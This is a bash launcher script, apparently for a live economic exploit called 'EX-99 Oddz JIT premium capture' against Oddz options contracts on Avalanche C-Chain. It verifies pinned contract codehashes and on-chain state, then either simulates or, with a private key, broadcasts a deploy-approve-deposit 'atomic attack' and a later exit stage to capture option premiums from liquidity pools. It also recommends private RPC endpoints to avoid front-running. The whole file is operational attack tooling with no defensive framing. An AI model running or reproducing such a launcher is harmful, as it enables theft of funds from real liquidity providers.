#!/usr/bin/env bash
# EX-99 Oddz JIT premium capture guarded launcher (Avalanche C-Chain, chain id 43114).
# Default --dry-run: full local Foundry simulation (atomic deposit+unlock, day14 warp, exit); no broadcast.
# --broadcast requires PRIVATE_KEY, CONFIRM_BROADCAST=YES_I_UNDERSTAND, STAGE=attack|exit, and
# ALLOW_PUBLIC_RPC=YES_I_UNDERSTAND when using the default public RPC (Avalanche has no canonical
# Flashbots/MEV-Blocker; use BROADCAST_RPC_URL to point at your own/trusted private RPC or validator endpoint).
set -euo pipefail
cd "$(dirname "$0")"

MODE="--dry-run"; STAGE="${STAGE:-attack}"
while [[ $# -gt 0 ]]; do
  case "$1" in
    --dry-run) MODE="--dry-run"; shift ;;
    --broadcast) MODE="--broadcast"; shift ;;
    --stage) STAGE="${2:?missing stage}"; shift 2 ;;
    *) echo "Usage: $0 [--dry-run|--broadcast] [--stage attack|exit]" >&2; exit 2 ;;
  esac
done
export STAGE

DEFAULT_RPC="https://api.avax.network/ext/bc/C/rpc"
RPC_URL="${RPC_URL:-$DEFAULT_RPC}"
BROADCAST_RPC_URL="${BROADCAST_RPC_URL:-$RPC_URL}"

LP="0x6a165bA195D9d331b2A1C9648328d409aA599465"
OM="0xcc57e143deE113B2d22f4b520BDFd2710E2B5C7E"
OS="0xF33ab37aeE56250756795e96ea1BaaCD693f824c"
USDC="0xA7D7079b0FEaD91F3e65f86E8915Cb59c1a4C664"
POOL1="0x968C496267214368ca654315473e207269094d2d"
POOL2="0x173CA11Fe27CA84F30A16528Ecd17781d3AaB987"
POOL3="0x24e2f34C2266A7A383175C27CF1452d83Ba7aBb9"
POOL4="0xb6Ff69c7446C3e5C85A54DCA2cD76ba559C70318"

EXPECT_LP="0xa38322684faef03a78afa290e1deb1573bc95aec7c4c3f1721c9926e5424c0b3"
EXPECT_OM="0x6645a39a829ed8ee0e78c81b5f2e46b9447bd0681912fef1323d5ca5ba3ced40"
EXPECT_OS="0x72d053c0fcff15070491daa9a0ef6ed12a03f078357e175596ed8daa966ab396"
EXPECT_USDC="0x4ad56fbbc7a5b1bb614492153e20443ee69d39579fdac4f63fccf1bbf1c752ef"
EXPECT_P1="0xd2a3bad325d8d75a6c6c53d3fc931a9ed6f08138cfc88873ec6b50fd2717973e"
EXPECT_P2="0xb5974dcf63f043a2c20d929a70b54f9b4711b8b6177b886cb6261836054cd118"
EXPECT_P3="0x03688305098475f05a768c99f7447293a8d0cecaa17f872d86292b9136a55239"
EXPECT_P4="0x3f111e4d6ec56ae980774d57cb605e26e0fcae05d28194bd6b499c80387348bc"

chain_id=$(cast chain-id --rpc-url "$RPC_URL")
if [[ "$chain_id" != "43114" ]]; then echo "ABORT: RPC_URL chain id=$chain_id expected 43114 (Avalanche C-Chain)" >&2; exit 1; fi
block=$(cast block-number --rpc-url "$RPC_URL")

for pair in "$LP:$EXPECT_LP:lp" "$OM:$EXPECT_OM:om" "$OS:$EXPECT_OS:os" "$USDC:$EXPECT_USDC:usdce" \
            "$POOL1:$EXPECT_P1:pool1" "$POOL2:$EXPECT_P2:pool2" "$POOL3:$EXPECT_P3:pool3" "$POOL4:$EXPECT_P4:pool4"; do
  IFS=: read -r addr expect name <<<"$pair"
  got=$(cast keccak "$(cast code "$addr" --rpc-url "$RPC_URL")")
  if [[ "$got" != "$expect" ]]; then echo "ABORT: codehash mismatch $name $addr got=$got expected=$expect" >&2; exit 1; fi
done

LOCKUP=$(cast call "$LP" "premiumLockupDuration()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
COUNT=$(cast call "$OS" "getOptionsCount()(uint256)" --rpc-url "$RPC_URL" | awk '{print $1}')
LPBAL=$(cast call "$USDC" "balanceOf(address)(uint256)" "$LP" --rpc-url "$RPC_URL" | awk '{print $1}')
P1ACT=$(cast call "$POOL1" "daysActiveLiquidity(uint256)(uint256)" 1702425600 --rpc-url "$RPC_URL" | awk '{print $1}')
P3ACT=$(cast call "$POOL3" "daysActiveLiquidity(uint256)(uint256)" 1782864000 --rpc-url "$RPC_URL" | awk '{print $1}')
if [[ "$LOCKUP" != "1209600" ]]; then echo "ABORT: premiumLockupDuration=$LOCKUP expected 1209600" >&2; exit 1; fi
if [[ "$COUNT" != "1128" ]]; then echo "ABORT: option count=$COUNT expected 1128" >&2; exit 1; fi
if [[ "$P1ACT" != "20388688" || "$P3ACT" != "107007802" ]]; then
  echo "ABORT: active liquidity changed pool1=$P1ACT (exp 20388688) pool3=$P3ACT (exp 107007802)" >&2; exit 1
fi

for id in 1125 1126 1127; do
  opt=$(cast call "$OS" "getOption(uint256)((uint8,address,uint256,uint256,uint256,uint256,uint256,address,uint8))" "$id" --rpc-url "$RPC_URL")
  state=${opt#(}; state=${state%%,*}
  if [[ "$state" != "0" ]]; then echo "ABORT: option $id state=$state expected Active(0)" >&2; exit 1; fi
done
echo "EX-99 preflight stage=$STAGE mode=$MODE chain=43114 block=$block"
echo "  codehashes OK (LP/OM/OS/USDC/4 pools)"
echo "  lockup=$LOCKUP options=$COUNT active_liquidity p1=$P1ACT p3=$P3ACT lp_usdce=$LPBAL (721984701 expected at pin)"

if [[ "$STAGE" == "attack" ]]; then
  A1="${USDC_DEPOSIT_POOL1:-291520624}"; A3="${USDC_DEPOSIT_POOL3:-204779376}"
  TOTAL=$((A1 + A3))
  echo "  planned deposit: pool1=$A1 pool3=$A3 total=$TOTAL micro-USDC.e"
elif [[ "$STAGE" == "exit" ]]; then
  : "${EXECUTOR_ADDRESS:?set EXECUTOR_ADDRESS for exit stage}"
  CODE=$(cast code "$EXECUTOR_ADDRESS" --rpc-url "$RPC_URL")
  if [[ "$CODE" == "0x" ]]; then echo "ABORT: EXECUTOR_ADDRESS has no code" >&2; exit 1; fi
  echo "  exit executor=$EXECUTOR_ADDRESS code_len=${#CODE}"
else
  echo "ABORT: unknown STAGE=$STAGE" >&2; exit 2
fi

if [[ "$MODE" == "--dry-run" ]]; then
  echo "  mode=DRY_RUN (no broadcast); running full local simulation (atomic attack + day14 warp + exit)..."
  DRY_RUN=1 forge script script/EX99Oddz.s.sol:EX99Oddz --rpc-url "$RPC_URL" -vv
  echo "DRY-RUN complete. No transaction sent."
  exit 0
fi

: "${PRIVATE_KEY:?set PRIVATE_KEY for --broadcast}"
if [[ "${CONFIRM_BROADCAST:-}" != "YES_I_UNDERSTAND" ]]; then
  echo "ABORT: set CONFIRM_BROADCAST=YES_I_UNDERSTAND to broadcast" >&2; exit 1
fi
if [[ "${ALLOW_PUBLIC_RPC:-}" != "YES_I_UNDERSTAND" && "$BROADCAST_RPC_URL" == "$DEFAULT_RPC" ]]; then
  echo "ABORT: Avalanche C-Chain has no canonical Flashbots/MEV-Blocker private mempool; using default public RPC requires explicit ALLOW_PUBLIC_RPC=YES_I_UNDERSTAND (recommended: set BROADCAST_RPC_URL to your own/trusted private RPC or validator endpoint)." >&2
  exit 1
fi
bcast_chain=$(cast chain-id --rpc-url "$BROADCAST_RPC_URL")
if [[ "$bcast_chain" != "43114" ]]; then echo "ABORT: BROADCAST_RPC_URL chain id=$bcast_chain expected 43114" >&2; exit 1; fi
OWNER=$(cast wallet address --private-key "$PRIVATE_KEY")
if [[ "$STAGE" == "attack" ]]; then
  BAL=$(cast call "$USDC" "balanceOf(address)(uint256)" "$OWNER" --rpc-url "$BROADCAST_RPC_URL" | awk '{print $1}')
  if [[ "$BAL" -lt "$TOTAL" ]]; then echo "ABORT: owner $OWNER USDC.e balance=$BAL < required $TOTAL" >&2; exit 1; fi
  echo "  owner=$OWNER usdc.e=$BAL OK; broadcasting deploy+approve+atomic attack..."
else
  echo "  owner=$OWNER; broadcasting exit() after day14 00:00 UTC..."
fi
DRY_RUN=0 STAGE="$STAGE" USDC_DEPOSIT_POOL1="${A1:-291520624}" USDC_DEPOSIT_POOL3="${A3:-204779376}" \
  forge script script/EX99Oddz.s.sol:EX99Oddz --rpc-url "$BROADCAST_RPC_URL" --broadcast -vv
echo "BROADCAST complete stage=$STAGE. Record EXECUTOR_ADDRESS from ExecutorDeployed log. Explorer: https://snowtrace.io/address/$LP"
